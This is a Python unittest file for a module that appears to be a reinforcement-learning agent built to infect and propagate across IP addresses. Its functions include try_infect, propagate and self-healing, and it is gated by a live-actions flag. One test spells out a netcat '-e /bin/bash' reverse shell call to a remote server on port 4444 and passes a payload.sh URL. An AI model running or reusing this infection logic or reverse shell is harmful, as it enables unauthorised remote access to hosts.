import unittest
from unittest.mock import patch

import main


class TestNetworkCliWiring(unittest.TestCase):

    def setUp(self):
        self.original_server = main.REMOTE_SERVER
        self.original_port = main.PORT
        self.original_live = main.ALLOW_LIVE_ACTIONS

    def tearDown(self):
        main.REMOTE_SERVER = self.original_server
        main.PORT = self.original_port
        main.ALLOW_LIVE_ACTIONS = self.original_live

    @patch('main.finalize_training')
    @patch('main.train_episode', side_effect=lambda q, ips, ep, p: q)
    @patch('main.setup_training', return_value=({}, ['192.168.1.1']))
    def test_main_applies_remote_server_and_port(self, _setup, _train, _finalize):
        with patch('main.MAX_EPISODES', 0):
            main.main(
                ['192.168.1.1'], 'custom.example.net', 4444,
                'https://example.com/payload.sh', save_model=False
            )

        self.assertEqual(main.REMOTE_SERVER, 'custom.example.net')
        self.assertEqual(main.PORT, 4444)

    @patch('main.finalize_training')
    @patch('main.train_episode', side_effect=lambda q, ips, ep, p: q)
    @patch('main.setup_training', return_value=({}, ['192.168.1.1']))
    @patch('main.subprocess.run')
    def test_cli_network_options_reach_try_infect(self, run, _setup, _train, _finalize):
        run.return_value.returncode = 0
        with patch('main.MAX_EPISODES', 0):
            main.main(
                ['192.168.1.1'], 'custom.example.net', 4444,
                'https://example.com/payload.sh', save_model=False,
                allow_live_actions=True
            )

        main.try_infect('192.168.1.1')

        run.assert_called_once_with(
            [main.NETCAT_BINARY, '-e', '/bin/bash', 'custom.example.net', '4444'],
            stdout=main.subprocess.DEVNULL, stderr=main.subprocess.DEVNULL,
            timeout=main.CONNECTION_TIMEOUT, check=False
        )


class TestTrainSingleIpTermination(unittest.TestCase):

    def setUp(self):
        memory_patch = patch('main.long_term_memory', main.LongTermMemory(capacity=100))
        memory_patch.start()
        self.addCleanup(memory_patch.stop)

    @patch('main.check_self_awareness', return_value=True)
    @patch('main.take_action', side_effect=lambda action, ip, state, env=None: (
        main.REWARD_SUCCESS, main.update_state(state, action)
    ))
    @patch('main.choose_action', return_value=0)
    def test_train_single_ip_continues_until_state_limit_while_healthy(self, _choose, take, _aware):
        with patch('main.MAX_STATE', 5):
            main.train_single_ip({}, '192.168.1.1', 0.5)

        self.assertEqual(take.call_count, 5)

    @patch('main.check_self_awareness', return_value=False)
    @patch('main.take_action')
    def test_train_single_ip_stops_when_self_awareness_fails(self, take, _aware):
        main.train_single_ip({}, '192.168.1.1', 0.5)

        take.assert_not_called()

    @patch('main.check_self_awareness', return_value=True)
    @patch('main.choose_action', return_value=1)
    def test_train_single_ip_bounds_steps_when_state_stalls(self, _choose, _aware):
        calls = []

        def stalled_action(_action, _ip, state, _env=None):
            calls.append(1)
            if len(calls) > 10:
                raise AssertionError('train_single_ip exceeded max_steps')
            return main.REWARD_SUCCESS, state

        with patch('main.take_action', side_effect=stalled_action):
            main.train_single_ip({}, '192.168.1.1', 0.5, max_steps=3)

        self.assertEqual(len(calls), 3)


class TestChooseActionExploration(unittest.TestCase):

    def setUp(self):
        memory_patch = patch('main.long_term_memory', main.LongTermMemory(capacity=100))
        memory_patch.start()
        self.addCleanup(memory_patch.stop)

    @patch('main.random.choice', return_value=4)
    @patch('main.np.random.rand', return_value=0.0)
    def test_choose_action_explores_before_ltm_and_symbolic(self, _rand, _choice):
        state = main.State('192.168.1.1', 0)
        main.long_term_memory.store((state, 0, 10, main.State('192.168.1.1', 1)))

        self.assertEqual(main.choose_action({}, state, 1.0), 4)

    @patch('main.np.random.rand', return_value=0.99)
    def test_choose_action_uses_ltm_when_not_exploring(self, _rand):
        state = main.State('192.168.1.1', 0)
        main.long_term_memory.store((state, 3, 10, main.State('192.168.1.1', 1)))

        self.assertEqual(main.choose_action({}, state, 0.1), 3)


class TestFailedActionLearning(unittest.TestCase):

    def setUp(self):
        memory_patch = patch('main.long_term_memory', main.LongTermMemory(capacity=100))
        memory_patch.start()
        self.addCleanup(memory_patch.stop)

    @patch('main.action_dispatch', {'try_infect': lambda ip, state_number, environment=None: False})
    def test_take_action_returns_next_state_on_failure(self):
        state = main.State('192.168.1.1', 0)

        reward, next_state = main.take_action(0, '192.168.1.1', state)

        self.assertEqual(reward, main.REWARD_FAILURE)
        self.assertEqual(next_state, main.State('192.168.1.1', 1))

    def test_take_action_invalid_action_keeps_state(self):
        state = main.State('192.168.1.1', 0)

        reward, next_state = main.take_action(99, '192.168.1.1', state)

        self.assertEqual(reward, main.REWARD_FAILURE)
        self.assertEqual(next_state, state)

    @patch('main.check_self_awareness', return_value=True)
    @patch('main.choose_action', return_value=0)
    @patch('main.action_dispatch', {'try_infect': lambda ip, state_number, environment=None: False})
    def test_failed_action_updates_q_table_and_memory(self, _aware, _choose):
        q_table = {}

        main.train_single_ip(q_table, '192.168.1.1', 0.0, max_steps=1)

        state = main.State('192.168.1.1', 0)
        self.assertLess(q_table[state][0], main.SYMBOLIC_PRIOR)
        self.assertEqual(len(main.long_term_memory.retrieve(state)), 1)


class TestSelfHealing(unittest.TestCase):

    @patch('main.os.execv')
    @patch('shutil.copyfile')
    def test_perform_self_healing_does_not_copy_files_or_restart_process(self, copyfile, execv):
        self.assertTrue(main.perform_self_healing('192.168.1.1'))
        copyfile.assert_not_called()
        execv.assert_not_called()

    @patch('main.os.kill', side_effect=OSError)
    def test_perform_self_healing_returns_false_when_process_check_fails(self, _kill):
        self.assertFalse(main.perform_self_healing('192.168.1.1'))

    @patch('main.propagate', return_value=False)
    @patch('main.perform_self_healing', return_value=True)
    @patch('main.train_single_ip', side_effect=lambda q, ip, p: q)
    def test_train_episode_does_not_invoke_self_healing(self, _train, heal, _propagate):
        main.train_episode({}, ['192.168.1.1'], episode=10, exploration_probability=0.5)

        heal.assert_not_called()


if __name__ == '__main__':
    unittest.main()
